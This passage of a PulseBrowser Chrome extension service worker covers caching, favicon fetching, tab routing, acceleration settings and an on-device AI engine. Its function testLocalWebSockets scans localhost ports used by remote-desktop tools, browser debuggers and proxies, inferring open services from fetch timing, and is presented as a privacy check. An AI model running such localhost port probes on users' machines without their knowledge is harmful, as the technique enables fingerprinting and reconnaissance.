        type: 'PULSE_HEARTBEAT',
        deviceActive: !!self.pulseDeviceActive,
        timestamp: ts,
        sharedState: {
          online: !!pulseGetFlag(PULSE_SHARED_INDEX.ONLINE_FLAG),
          requests: pulseGetFlag(PULSE_SHARED_INDEX.REQUEST_COUNT),
          cacheHits: pulseGetFlag(PULSE_SHARED_INDEX.CACHE_HIT_COUNT),
          cacheMisses: pulseGetFlag(PULSE_SHARED_INDEX.CACHE_MISS_COUNT),
          apiLastTs: pulseGetFlag(PULSE_SHARED_INDEX.API_LAST_TS),
          heartbeatTs: pulseGetFlag(PULSE_SHARED_INDEX.HEARTBEAT_TS)
        }
      });
    });
  });
}

// ============================================================
// ⭐ MULTITHREADED MICRO-SCHEDULER (SAFE, PASSIVE, NON-INTRUSIVE)
// ============================================================

const PW_AUTO_THREAD = true;

const PW_TASKS = [];
let PW_RUNNING = false;

function pwThread(fn) {
  PW_TASKS.push(fn);
  console.log(PW_TASKS);
  if (!PW_RUNNING) pwRun();
}

async function pwRun() {
  PW_RUNNING = true;
  while (PW_TASKS.length) {
    const task = PW_TASKS.shift();
    try { await task(); }
    catch (e) { /* ignore */ }
    await Promise.resolve(); // yield
  }
  PW_RUNNING = false;
}

// // Drop this right inside your site tabs / orchestrator loops
// function getLocalMemoryLayer() {
//   if (!performance || !performance.memory) {
//     return { status: "Standard Engine Active" };
//   }

//   // Native V8 Engine Hooks (No permissions required, works on Stable Channel)
//   const heap = performance.memory;
//   LocalMemoryLayerMB = Number(((heap.usedJSHeapSize / 1024 / 1024).toFixed(2)).replace(" MB", ""));
//   LocalMemoryLayerMB = LocalMemoryLayerMB.toFixed(2);

//   return {
//     usedHeapMB: (heap.usedJSHeapSize / 1024 / 1024).toFixed(2) + " MB",
//     totalHeapMB: (heap.totalJSHeapSize / 1024 / 1024).toFixed(2) + " MB",
//     heapLimitMB: ((heap.jsHeapSizeLimit) / 1024 / 1024).toFixed(2) + " MB"
//   };
// }


// ============================================================
// ⭐ MESSAGE CHANNEL — Page ↔ Service Worker communication
// ============================================================

self.addEventListener('message', event => {
  const msg = event.data;
  const realm = event.realm;
  const options = event.options;

  if (msg && msg.type === 'PULSE_DEVICE_ON') {
    self.pulseDeviceActive = true;
    sendPulseHeartbeat();
  }

  if (msg && msg.type === 'PULSE_WARM_BOOT') {
    self.pulseDeviceActive = true;
    sendPulseHeartbeat();

    // Send response back to the specific tab/client
    if (event.source) {
      event.source.postMessage({
        type: 'PULSE_DEVICE_ACK',
        status: 'ACTIVE'
      });
    }
  }

  // Inside your message listener (e.g., chrome.runtime.onMessage.addListener((msg, sender) => { ... }))
  if (msg && msg.type === 'PULSE_MEMORY_TAB') {
    // Use Number.isFinite so a valid 0 MB reading isn't skipped as falsy
    if (typeof realm === 'string' && Number.isFinite(Number(options))) {
      // 1. Update only the matching tab/siteOrigin in the map (create a composite key with sender.tab.id if two tabs share the same origin)
      const tabKey = pulseTabs[realm] ? `${pulseTabs[realm]}_${realm}` : realm;
      tabMemoryMap[tabKey] = Number(options);
      // 2. Add up all entries in the map for the total
      WeLocalMemoryLayerMB = Object.values(tabMemoryMap).reduce((sum, mb) => sum + mb, 0);
      console.log("Receiving Memory from Realm Tab: ", WeLocalMemoryLayerMB);
    }
  }

  if (msg && msg.type === 'PULSE_ASSUMED_VALUE') {
    WeassumedValue = WeassumedValue + msg.assumedValue;
    console.log("Receiving Message from Realm Tab: " + msg, msg.assumedValue);
  }

  if (msg && msg.type === 'PULSE_DEVICE_OFF') {
    self.pulseDeviceActive = false;
    sendPulseHeartbeat();
  }

  if (msg && msg.type === 'PULSE_HEARTBEAT_REQUEST') {
    sendPulseHeartbeat();
  }

  if (msg && msg.type === 'STAY_AWAKE') {
    self.pulseDeviceActive = true;
    if (typeof chrome !== 'undefined' && chrome.power) {
      chrome.power.releaseKeepAwake();
    }
  }

  // Shared buffer request from page/worker
  if (msg && ((event.data === "PULSE_SHARED_BUFFER_REQUEST") || (msg.type === "PULSE_SHARED_BUFFER_REQUEST"))) {
    event.source.postMessage({
      type: "PULSE_SHARED_BUFFER",
      buffer: PULSE_SHARED_BUFFER
    });
  }

  if (msg && msg.prefetch) {
    const url = msg.prefetch;

    if (
      url.includes('-TEST') ||
      url.includes('/PulseAdmin')
    ) {
      return;
    }

    event.waitUntil(
      (async () => {
        try {
          const cached = await getSharedResponse(url);
          if (cached) return;

          const resp = await fetch(url);
          if (resp && resp.ok) {
            if (PW_AUTO_THREAD) {
              pwThread(() => putSharedResponse(url, resp.clone()));
            } else {
              await putSharedResponse(url, resp.clone());
            }
          }
        } catch (err) {
          console.warn('SW Prefetch failed:', url, err);
        }
      })()
    );
  }
});

function makeOfflineKey(url) {
  // Already has pw=offline → return as-is
  if (url.includes("pw=offline")) return url;
  if (url.includes("pw=moment")) return url;

  // Remove trailing slash ONLY if it's not the root
  let clean = url;
  if (clean.endsWith("/") && clean.length > 1) {
    clean = clean.slice(0, -1);
  }

  // Add ?pw=offline or &pw=offline depending on existing query
  const separator = clean.includes("?") ? "&" : "?";
  let decision = clean + separator + "pw=offline";
  return decision;
}

async function cacheMyBlob(cache, url, myBlob) {
  if (!cache) cache = await caches.open(CACHE_NAME);
  // 1. Wrap the Blob in a Response object
  const response = new Response(myBlob, {
    headers: { 
      'Content-Type': myBlob.type,
      'Content-Length': myBlob.size
    }
  });
  // 2. Put it in the cache using a URL or custom string as the key
  await cache.put(url, response);
}


self.addEventListener("activate", (event) => {
  console.log("%c[PULSEBROWSER OS KERNEL] Activated",
    "color:#00FF9C; font-weight:bold; font-family:monospace;");
  event.waitUntil(self.clients.claim());
  sendPulseHeartbeat();
});

self.addEventListener('fetch', event => {
  const req = event.request;
  
  // Only cache GET requests
  if (!ServiceWorkerOnline) return;

  if (req.method !== 'GET') return;
   // 🚀 FIX: Skip WebAssembly, Netlify functions, PULSE-PORT bundles, and live APIs so they never get cached stale
  if (
    req.url.endsWith('.wasm') ||
    req.url.includes('.wasm') ||
    req.url.includes('/.netlify/functions/') ||
    req.url.includes('/PULSE-PORT/') ||
    /^https:\/\/port\./i.test(req.url) ||
    req.url.includes('neurolov') ||
    req.url.includes('mellowtel.') ||
    req.url.includes('amazonaws.') ||
    req.url.includes('supabase') ||
    req.url.includes('speed.cloudflare.com')
  ) {
     return; // Bypasses service worker caching entirely
  }
  // 🚀 FIX: Only intercept HTTPS requests; let HTTP bypass the SW
  if (req.url.startsWith('http://')) {
    return; 
  }
  // Skip extension & WebLLM/HuggingFace model CDN URLs so AI downloads never stall in SW fetch cache
  if (
    req.url.includes('chrome://extensions') ||
    req.url.startsWith('chrome-extension://') ||
    req.url.includes('huggingface.co') ||
    req.url.includes('hf.co') ||
    req.url.includes('/mlc-ai/') ||
    req.url.includes('raw.githubusercontent.com')
  ) {
     return;
  }  
  if (req) event.respondWith(handlePulseRequest(req));
});

console.log("%c[PULSEBROWSER OS KERNEL] PBCompanion.js (Ultra Edition v12.0) Loaded",
  "color:#00FF9C; font-weight:bold; font-family:monospace;");

console.log("[PULSEBROWSER OS KERNEL] Initializing PulseWorld with Accelerated Modules:", now);

const EXTENSION_SETTINGS_KEY = "pulseworldSettings";

// ---------------------------------------------------------
// ⭐ TINYPNG-STYLE COMPRESSION (Canvas → WebP)
// ---------------------------------------------------------
async function compressImageTinyPNGStyle(blob) {
  return new Promise((resolve) => {
    const img = new Image();

    img.onload = () => {
      try {
        const canvas = document.createElement("canvas");
        canvas.width = img.width;
        canvas.height = img.height;

        const ctx = canvas.getContext("2d");
        ctx.drawImage(img, 0, 0);

        canvas.toBlob(
          (compressed) => {
            resolve(compressed || blob); // fallback
          },
          "image/webp",
          0.82
        );
      } catch (err) {
        console.warn("Compression failed, fallback to original blob:", err);
        resolve(blob);
      }
    };

    img.onerror = () => {
      console.warn("Image load failed during compression, fallback.");
      resolve(blob);
    };

    img.src = URL.createObjectURL(blob);
  });
}


// ---------------------------------------------------------
// ⭐ FETCH → COMPRESS → BASE64 → STORE
// ---------------------------------------------------------
async function fetchAndStoreIcon(host, iconUrl) {
  // ⭐ 1. Check cache first
  if (PBROWSERFAVICON_CACHE[host]) {
    const cached = PBROWSERFAVICON_CACHE[host];
    // Valid Base64 favicon
    if (typeof cached === "string" &&
        cached.startsWith("data:image") &&
        cached.length > 50) {
      return cached;
    }
    // Valid fallback URL
    if (cached.startsWith("http")) {
      return cached;
    }
  }
  // ⭐ 2. No valid cache → fetch
  try {
    const response = await fetch(iconUrl);
    const osfallback = chrome.runtime.getURL("PulseOSBubble.png"); // ← your OS bubble icon

    // ⭐ HARD STOP: do NOT blob invalid responses
    if (!response.ok) {
      console.warn("Invalid favicon response:", iconUrl, response.status);
      if (!PBROWSERFAVICON_CACHE[host]) PBROWSERFAVICON_CACHE[host] = osfallback;
      saveCache();
      return osfallback; // ← triggers your fallback system
    }

    const blob = await response.blob();

    // ⭐ Fallback if blob is empty
    if (!blob || blob.size === 0) {
      console.warn("Empty favicon blob, falling back:", osfallback);
      PBROWSERFAVICON_CACHE[host] = osfallback;
      saveCache();
      return osfallback;
    }

    // // ⭐ Decode-test the blob
    // const valid = await isBlobValidImage(blob);
    // if (!valid) {
    //   console.warn("Corrupted favicon detected:", iconUrl);
    //   PBROWSERFAVICON_CACHE[host] = osfallback;
    //   saveCache();
    //   return osfallback;
    // }

    const reader = new FileReader();

    return new Promise((resolve) => {
      reader.onloadend = () => {
        const base64 = reader.result;
        // ⭐ Validate Base64
        if (
          !base64 ||
          typeof base64 !== "string" ||
          base64.trim() === "" ||
          (base64.startsWith("data:") && base64.length < 20) ||
          base64.startsWith("data:text")
        ) {
          console.warn("Invalid Base64 favicon, falling back:", iconUrl);
          PBROWSERFAVICON_CACHE[host] = iconUrl;
          saveCache();
          resolve(iconUrl);
          return;
        }
        // ⭐ Save compressed Base64
        PBROWSERFAVICON_CACHE[host] = base64;
        saveCache();
        resolve(base64);
      };

      reader.onerror = () => {
        console.warn("FileReader failed, falling back:", iconUrl);
        PBROWSERFAVICON_CACHE[host] = iconUrl;
        saveCache();
        resolve(iconUrl);
      };

      reader.readAsDataURL(blob);
    });

  } catch (err) {
    console.warn("Favicon fetch failed:", iconUrl, err);
    // ⭐ Last resort fallback
    PBROWSERFAVICON_CACHE[host] = iconUrl;
    saveCache();
    return iconUrl;
  }
}


async function getUserConformity() {
  chrome.identity.getProfileUserInfo({ accountStatus: 'ANY' }, (userInfo) => {
    if (!userInfo.id) {
      console.log("Not signed into Chrome.");
      return;
    }

    // userInfo.id is an opaque string (e.g., "108294719283746519283")
    // userInfo.email is "" because "identity.email" was omitted
    const currentId = userInfo.id;

    chrome.storage.local.get(['savedUserId'], (result) => {
      if (result.savedUserId === currentId) {
        console.log("Match: Same Google account.");
      } else {
        console.log("Mismatch: Different Google account (or first run).");
        chrome.storage.local.set({ savedUserId: currentId });
      }
    });
  });
}

async function getFavicon(url, flags = {}) {
  let u;
  try {
    u = new URL(url);
  } catch {
    return null;
  }
  let host = u.hostname;
  // ⭐ Preserve www if explicitly present
  if (url.includes("www.") && !host.startsWith("www.")) {
    host = "www." + host;
  }
  // ⭐ Default favicon URL
  let iconURL = `https://${host}/favicon.ico`;
  // ⭐ Strip subdomains unless it's "www"
  const parts = host.split(".");
  if (parts.length > 2 && parts[0] !== "www") {
    const root = parts.slice(parts.length - 2).join(".");
    iconURL = `https://${root}/favicon.ico`;
  }

  let icon = iconURL;
  // ⭐ Special external cases
  try {
    if (host.includes("google.com")) {
      iconURL = "https://www.google.com/favicon.ico";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    if (host.includes("mail.google.com") || host.includes("gmail.com")) {
      iconURL = "https://ssl.gstatic.com/ui/v1/icons/mail/images/favicon5.ico";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    if (host.includes("chase.com")) {
      iconURL = "https://www.chase.com/etc/designs/chase-ux/favicon.ico";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    if (host.includes("office.com")) {
      iconURL = "https://res.cdn.office.net/officehub/images/content/images/unauth-copilotcom/favicon-copilot-brand-refresh-23392c1f66.ico";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    if (host.includes("github.com")) {
      iconURL = "https://github.githubassets.com/favicons/favicon.svg";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    if (host.includes("youtube.com")) {
      iconURL = "https://www.youtube.com/s/desktop/fe2e0b8b/img/favicon_32x32.png";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    if (host.includes("discord.com")) {
      iconURL = "https://discord.com/assets/847541504914fd33810e70a0ea73177e.ico";
      icon = await fetchAndStoreIcon(host, iconURL);
      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

  } catch {
    PBROWSERFAVICON_CACHE[host] = iconURL;
    saveCache();
    return iconURL;
  }

  // ⭐ Cached → return instantly
  if (PBROWSERFAVICON_CACHE[host]) {
    console.log(
      "%c[PULSEBROWSER OS KERNEL] SAVED FAVICON LOCATED: " + host,
      "color:#00FF9C; font-weight:bold; font-family:monospace;"
    );
    return PBROWSERFAVICON_CACHE[host];
  }

  // ⭐ PulseWorld realm detection (automatic)
  const PW_REALMS = {
    "pulseworld.net": "PWFavIcon.ico",
    "pulseworld.biz": "PWBFavIcon.ico",
    "pulseworld.me": "PWIFavIcon.ico",
    "pulseworld.money": "PWMFavIcon.ico",
    "binaryos.net": "BOFavIcon.ico",
    "booleanlogic.net": "BLFavIcon.ico",
    "gpuprocessing.net": "GPFavIcon.ico",
    "serviceworker.net": "SWFavIcon.ico",
    "orbitalmap.net": "OMFavIcon.ico"
  };

  const realmKey = Object.keys(PW_REALMS).find(domain => host.endsWith(domain));

  try {
    if (realmKey) {
      iconURL = `${u.origin}/${PW_REALMS[realmKey]}`;
      icon = await fetchAndStoreIcon(host, iconURL);

      PBROWSERFAVICON_CACHE[host] = icon;
      saveCache();
      return icon;
    }

    // ⭐ Normal external favicon fetch
    icon = await fetchAndStoreIcon(host, iconURL);
    PBROWSERFAVICON_CACHE[host] = icon;
    saveCache();
    return icon;

  } catch {
    PBROWSERFAVICON_CACHE[host] = iconURL;
    saveCache();
    return iconURL;
  }
}

// ---------------------------------------------------------------------------
// HOME UNIVERSE (Your 9 domains)
// ---------------------------------------------------------------------------
const PB_HOMES = [
  "www.pulseworld.me",
  "www.pulseworld.money",
  "www.pulseworld.biz",
  "www.binaryos.net",
  "www.booleanlogic.net",
  "www.gpuprocessing.net",
  "www.serviceworker.net",
  "www.orbitalmap.net",
  "www.pulseworld.net"
];

function IsPartner(origin) {
  return origin.includes("fordfamilyretail")
      || origin.includes("peacesmokeshop")
      || origin.includes("crocsbar")
      || origin.includes("peace-smokeshop")
      || origin.includes("peacesmoke-shop")
      || origin.includes("chromewebstore")
      || origin.includes("fordfamilydistribution")
      || origin.includes("peace-smoke-shop")
      || origin.includes("fordfamilymanagement");
}

function isFavicon(origin) {
  return /favicon|\.ico(\?|#|$)/i.test(String(origin || ""));
}

function isChrome(origin) {
  return origin.includes("chrome:");
}

function isPulseWorld(origin) {
  return origin.includes("pulseworld.net")
      || origin.includes("orbitalmap.net")
      || ((origin.includes("mcbbhkdjpaakjabngfjmaeihnoilognk") || origin.includes("opfhikeeenmhpcbcigjfnbfhedidmhgf") || origin.includes("kkidimiknkgfkjplagaohacidaagcbjg")) && (origin.includes("chromewebstore") || origin.includes("chrome")))
      || origin.includes("booleanlogic.net")
      || origin.includes("binaryos.net")
      || origin.includes("serviceworker.net")
      || origin.includes("gpuprocessing.net")
      || origin.includes("pulseworld.me")
      || origin.includes("pulseworld.money")
      || origin.includes("pulseworld.biz");
}
// ---------------------------------------------------------------------------
// DOMAIN CLASSIFIER
// ---------------------------------------------------------------------------
function pbDomainClass(url) {
  if (isPulseWorld(url)) return "PulseWorld";
  if (IsPartner(url)) return "Partner";
  if (isChrome(url)) return "Chrome";
  let warmclass = false;
  console.log(warmTargets);
  if (warmTargets.length > 0) {
    warmTargets.forEach(origin => {
      let host = new URL(origin).hostname;
      host = host.replace("https://","");
      host = host.replace("www.","");
      host = host.endsWith("/") ? host.slice(0, -1) : host;
      if (url.includes(host)) warmclass = true;
    });
    if (warmclass) return "Warm-Galaxy";
  }
  console.log(temporaryLinks);
  if (temporaryLinks.length > 0) {
    temporaryLinks.forEach(origin => {
      let host = new URL(origin).hostname;
      host = host.replace("https://","");
      host = host.replace("www.","");
      host = host.endsWith("/") ? host.slice(0, -1) : host;
      if (url.includes(host)) warmclass = true;
    });
    if (warmclass) return "Warm-Nova";
  }
  return "WWW";
}

chrome.tabs.onActivated.addListener(async (activeInfo) => {
  const tab = await chrome.tabs.get(activeInfo.tabId);
  let url = activeInfo.url || tab.url;
  if (url.includes("http")) {
    chrome.sidePanel.setOptions({
      tabId: activeInfo.tabId,
      path: "PBPopup.html",
      enabled: true
    });
  }
  let title = tab.title;
  let page = tab.page;
  let origin = url;

  if (url.includes("newtab")) {
    // url = "impulse://newtab"
    // PulseRealmState.lastURL = url;
    // PulseRealmState.lastPage = "NewTab";
    // PulseRealmState.lastDomainClass = "PulseWorld";
    // PulseRealmState.lastTitle = "PulseBrowser OS Console";
  } else {
    if (url.includes("PulseWorldAuthority")) {
      PulseRealmState.lastDomainClass = "Not Exactly Sure...";
    } else {
      const domainClass = pbDomainClass(url);
      PulseRealmState.lastDomainClass = domainClass;
    }
    
    PulseRealmState.lastURL = url;
    PulseRealmState.lastPage = page;
    PulseRealmState.lastTitle = title;
    PulseRealmState.navHistory.push(url);
    PB_LOG2.event("PBNAV_EVENT", url);
    
    // Case A: Chrome treats impulse://PulseWorldBank as a direct unknown-scheme navigation
    if (/^impulse:\/\//i.test(url)) {
      const route = url.replace(/^impulse:\/\//i, '');
      chrome.tabs.update(activeInfo.tabId, {
        url: `https://www.pulseworld.net?impulse=${encodeURIComponent(route)}`
      });
      return;
    }

    // Case B: Chrome turns "impulse://PulseWorldBank" into a Google Search query (?q=impulse%3A%2F%2F...)
    try {
      const parsed = new URL(url);
      const query = parsed.searchParams.get('q') || '';
      if (/^impulse:\/\//i.test(query.trim())) {
        const route = query.trim().replace(/^impulse:\/\//i, '');
        chrome.tabs.update(activeInfo.tabId, {
          url: `https://www.pulseworld.net?impulse=${encodeURIComponent(route)}`
        });
      }
    } catch (e) {
      // Ignore non-standard URLs
    }
  }

  // Temporal navigation warm
  if (typeof PBTemporalCache?.noteNavigation === "function") {
    PBTemporalCache.noteNavigation(url);
  }
  if (typeof PBTemporalCache?.warmRecentAssets === "function") {
    PBTemporalCache.warmRecentAssets(origin);
  }
  // Universal boost warm-path
  if (typeof PBUniversalBoost2?.warmTab === "function") {
    PBUniversalBoost2.warmTab(tab);
  }
});

/**
 * High-risk local ports that indicate remote viewing, screen sharing,
 * traffic interception (proxies), or exposed debugging interfaces.
 */
const PRIVACY_RISK_PORTS = {
  // Remote Desktop & Screen Sharing (CRITICAL - Someone can see/control your screen)
  3389: { name: 'RDP (Windows Remote Desktop)', level: 'CRITICAL', category: 'Remote Screen' },
  5800: { name: 'VNC (HTTP Web Access)', level: 'CRITICAL', category: 'Remote Screen' },
  5900: { name: 'VNC (Main Remote Display)', level: 'CRITICAL', category: 'Remote Screen' },
  5901: { name: 'VNC (Display :1)', level: 'CRITICAL', category: 'Remote Screen' },
  5902: { name: 'VNC (Display :2)', level: 'CRITICAL', category: 'Remote Screen' },
  5938: { name: 'TeamViewer', level: 'CRITICAL', category: 'Remote Screen' },
  6568: { name: 'AnyDesk', level: 'CRITICAL', category: 'Remote Screen' },
  7070: { name: 'AnyDesk / RustDesk', level: 'CRITICAL', category: 'Remote Screen' },
  21115: { name: 'RustDesk (NAT Type Test)', level: 'CRITICAL', category: 'Remote Screen' },
  21116: { name: 'RustDesk (ID/Heartbeat)', level: 'CRITICAL', category: 'Remote Screen' },
  21117: { name: 'RustDesk (Relay)', level: 'CRITICAL', category: 'Remote Screen' },

  // Browser & System Debugging (CRITICAL - Exposes session data, cookies, and DOM)
  9222: { name: 'Chrome / Edge Remote Debugging', level: 'CRITICAL', category: 'Session Exposure' },
  9229: { name: 'Node.js Inspector / Debugger', level: 'CRITICAL', category: 'Session Exposure' },

  // Local Proxies & Traffic Interception (WARNING - Traffic routing/inspection, though sometimes dev tools)
  1080: { name: 'SOCKS4/5 Proxy', level: 'WARNING', category: 'Traffic Proxy' },
  3128: { name: 'Squid / HTTP Proxy', level: 'WARNING', category: 'Traffic Proxy' },
  8080: { name: 'HTTP Proxy / Alt Web', level: 'WARNING', category: 'Traffic Proxy' },
  8118: { name: 'Privoxy (HTTP Proxy)', level: 'WARNING', category: 'Traffic Proxy' },
  8888: { name: 'Fiddler / Charles Proxy / Jupyter', level: 'WARNING', category: 'Traffic Proxy' },
  9050: { name: 'Tor SOCKS Proxy', level: 'WARNING', category: 'Traffic Proxy' },
  9150: { name: 'Tor Browser SOCKS Proxy', level: 'WARNING', category: 'Traffic Proxy' },
};

/**
 * Probes localhost ports cleanly using no-cors fetch timing + response detection,
 * avoiding WebSocket handshake console spam.
 *
 * @param {number[]} [ports] - Optional array of ports to filter. Defaults to all PRIVACY_RISK_PORTS.
 * @param {number} [timeoutMs=400] - Max wait time per port in milliseconds.
 * @returns {Promise<{inUse: object[], free: number[], details: object[]}>}
 */
async function testLocalWebSockets(ports = null, timeoutMs = 400) {
  const riskPortNumbers = Object.keys(PRIVACY_RISK_PORTS).map(Number);

  const targetPorts = Array.isArray(ports)
    ? ports.filter((p) => riskPortNumbers.includes(p))
    : riskPortNumbers;

  const probePort = async (port) => {
    const start = performance.now();
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs);

    const buildResult = (inUse, reason) => ({
      port,
      inUse,
      reason,
      durationMs: Math.round(performance.now() - start),
      ...PRIVACY_RISK_PORTS[port],
    });

    try {
      // An opaque response means an HTTP/WS server accepted the TCP connection
      await fetch(`http://127.0.0.1:${port}/`, {
        mode: 'no-cors',
        cache: 'no-store',
        signal: controller.signal,
      });
      clearTimeout(timer);
      return buildResult(true, 'http_or_ws_listener_active');
    } catch (err) {
      clearTimeout(timer);
      const elapsed = performance.now() - start;

      // Aborted by our timer -> port accepted TCP SYN or hung (non-HTTP binary protocol like RDP/VNC/SOCKS)
      if (err.name === 'AbortError') {
        return buildResult(true, 'non_http_tcp_service_active');
      }

      // Non-HTTP services (RDP, VNC, TeamViewer, AnyDesk) often send raw binary banners
      // causing ERR_INVALID_HTTP_RESPONSE after TCP handshake (> 15ms), whereas closed ports
      // immediately send TCP RST (< 15ms).
      if (elapsed > 15) {
        return buildResult(true, 'binary_tcp_service_active');
      }

      return buildResult(false, 'connection_refused');
    }
  };

  const details = await Promise.all(targetPorts.map(probePort));
  const inUse = details.filter((d) => d.inUse);
  const free = details.filter((d) => !d.inUse).map((d) => d.port);

  // --- Console Output (Warnings & Logs Only, Zero console.error) ---
  if (inUse.length === 0) {
    console.log('%c[Port Scan] Clean: No worrisome local ports detected.', 'color: #2e7d32; font-weight: bold;');
  } else {
    const critical = inUse.filter((d) => d.level === 'CRITICAL');
    const warnings = inUse.filter((d) => d.level === 'WARNING');

    console.group(`%c[Port Scan] ⚠️ ${inUse.length} Worrisome Port(s) Active`, 'color: #ed6c02; font-weight: bold;');

    if (critical.length > 0) {
      console.warn('🚨 HIGHLY WORRISOME (Active Remote Access or Browser Debugging):');
      critical.forEach((item) => {
        console.warn(
          `   • Port ${item.port} [${item.category}]: ${item.name} (${item.reason} in ${item.durationMs}ms)`
        );
      });
    }

    if (warnings.length > 0) {
      console.warn('⚠️ MODERATELY WORRISOME (Proxies / Traffic Interception - verify if intentional):');
      warnings.forEach((item) => {
        console.warn(
          `   • Port ${item.port} [${item.category}]: ${item.name} (${item.reason} in ${item.durationMs}ms)`
        );
      });
    }

    console.groupEnd();
  }

  return { inUse, free, details };
}


// ============================================================================
//  PBAccelerator.js — PulseBrowser Acceleration Engine (Ultra Edition v10.0)
//  Fully automatic: DNS/TLS/Protocol warm, preconnect, preload, prefetch,
//  GPU warm, decode warm, realm warm, sibling warm, asset warm, nav-driven.
//  All systems ON by default. Buttons are optional, not required.
// ============================================================================

console.log("%c[PULSEBROWSER] PBAccelerator (Ultra Edition v10.0) loaded",
  "color:#00C8FF; font-weight:bold; font-family:monospace;");

// ---------------------------------------------------------------------------
// SETTINGS LOADER (but we force sane defaults ON)
// ---------------------------------------------------------------------------

async function getSettings() {
  return new Promise((resolve) => {
    chrome.storage.sync.get(PB_SW_SETTINGS, (data) => {
      const S = data || PB_SW_SETTINGS;

      // Force all acceleration systems ON by default
      S.accelDNSWarm      = S.accelDNSWarm      !== false;
      S.accelTLSWarm      = S.accelTLSWarm      !== false;
      S.accelPreconnect   = S.accelPreconnect   !== false;
      S.accelPreload      = S.accelPreload      !== false;
      S.accelPrefetch     = S.accelPrefetch     !== false;
      S.accelGPUWarm      = S.accelGPUWarm      !== false;
      S.accelDecodeWarm   = S.accelDecodeWarm   !== false;
      S.accelRealmWarm    = S.accelRealmWarm    !== false;
      S.accelAutoNav      = S.accelAutoNav      !== false; // auto on navigation
      S.accelHomeWarmBoot = S.accelHomeWarmBoot !== false; // auto warm boot for home universe
      S.experimentalQuantumRouting = S.experimentalQuantumRouting !== false; 
      S.accelModuleWarmBoot = S.accelModuleWarmBoot !== false;
      S.enablePulseEarnOverlay = S.enablePulseEarnOverlay !== false; 
      S.enablePulsePalConsole = S.enablePulsePalConsole !== false;
      S.enableDevOverlay = S.enableDevOverlay !== false; 
      S.enableDevCaches = S.enableDevCaches !== false;
      S.enablePulseEarnerEngine = S.enablePulseEarnerEngine !== false;
      S.enablePulsePal = S.enablePulsePal !== false;
      PB_LOG2.load("getSettings()", S);
      resolve(S);
    });
  });
}

// ---------------------------------------------------------------------------
// ASSET TARGETS (JS/CSS/WASM/JSON)
// ---------------------------------------------------------------------------
const PB_ASSETS = [
  "/", "/index.html", "/DriftCompanion.js", "/PWFavIcon.ico", "/PWMFavIcon.ico", "/PWBFavIcon.ico", "/PWManifest.json",
  "/site.webmanifest", "/404.html", "/_EXPRESSIONS/_PEX/BUILD/PulseWorldBarrier-Alpha.webp.pex",
  "/_EXPRESSIONS/_PEX/BUILD/PulseEngine.webp.pex", "/_EXPRESSIONS/_PEX/BUILD/PulseWorldOSBootLoader.webp.pex",
  "/_EXPRESSIONS/_PEX/BUILD/PulseWorldOSLogo.webp.pex", "/_EXPRESSIONS/_PEX/BUILD/AIOvermindPal.webp.pex",
  "/_EXPRESSIONS/_PEX/BUILD/AIOvermindPal3.webp.pex", "/_EXPRESSIONS/_VIDEOS/PulseWorldOSBoot2",
  "/PULSEConfig/PulseWorldReality.txt","/PULSEConfig/PulseWorldInventory.txt","/PULSEConfig/PulseWorldBusiness.txt",
  "/PULSEConfig/PulseWorldRewards.txt", "/PULSEConfig/PulseWorldVault.txt", "/PULSEConfig/PulseWorldExtensions.txt"
];

const PB_GENERIC_ASSETS = [
  "/", 
  "/favicon.ico",
  "/manifest.json",
  "/robots.txt",
  "/sitemap.xml",
  "/logo.png",
  "/index.html",
  "/main.js",
  "/styles.css"
];

function isOffline(origin) {
  return origin.includes("pw=offline");
}

function isAMoment(origin) {
  return origin.includes("pw=moment");
}


// ============================================================================
// HIGHER AI (WebLLM) — Phase 2
//  • ONE shared engine (created once, reused for every prompt)
//  • Requests run one at a time (queue), each with an id
//  • The finished reply is PUSHED to the open PulseBrowser page (PB_HIGHER_REPLY)
//    instead of only being logged. If no page is open it is kept in
//    HigherIntellect and delivered on the next PB_GATHER_ORDERS poll (once).
//  • ON-DEMAND: engine only loads when the user enables it (PB_HIGHER_ENABLE)
//  • GPU CHECK: detects VRAM and picks the right model size automatically
//  • MODEL REGISTRY: Qwen default, Llama available, easy to add more
// ============================================================================

// ---- State & Shared Config (imported from PBHigherModels.js) ---------------
let higherEnginePromise = null;
let higherEngineInstance = null;
let higherEngineReady = false;
let higherEngineLoading = false;
let higherEngineError = null;
let higherLastProgress = null;
let higherEngineEpoch = 0;
let higherQueue = Promise.resolve();
let higherReqCounter = 0;
let HigherIntellectId = null;
let HigherIntellectPrompt = null;
let higherEnabled = false;
let higherUserDisabled = false;
let higherUserChosen = false;
let higherActiveModelKey = null;
let higherGpuInfo = null;
let higherOffscreenCreating = null;
let higherControlQueue = Promise.resolve();

function enqueueHigherControl(fn) {
  const run = higherControlQueue.then(fn, fn);
  higherControlQueue = run.catch(() => {});
  return run;
}

function canUseHigherOffscreen() {
  return typeof chrome !== "undefined" && Boolean(chrome.offscreen && chrome.offscreen.createDocument);
}

async function hasLiveHigherOffscreen() {
  if (!canUseHigherOffscreen()) return false;
  try {
    if (typeof chrome.runtime.getContexts === "function") {
      const contexts = await chrome.runtime.getContexts({
        contextTypes: ["OFFSCREEN_DOCUMENT"],
        documentUrls: [chrome.runtime.getURL("PBHigherAI.html")],
      });
      return Boolean(contexts && contexts.length > 0);
    }
  } catch (_) {}
  return false;
}

function persistHigherState(patch) {
  return new Promise((resolve) => {
    try {
      chrome.storage.local.set(patch, () => {
        void chrome.runtime.lastError;
        resolve();
      });
    } catch (_) {
      resolve();
    }
  });
}

// ============================================================================
//  SHARED DUAL-AI CONTEXT BUS (Prime Nano <-> Higher AI <-> DeepAgents Swarm)
//  Stores concise rolling summaries (never auto-greetings) so both Nano and
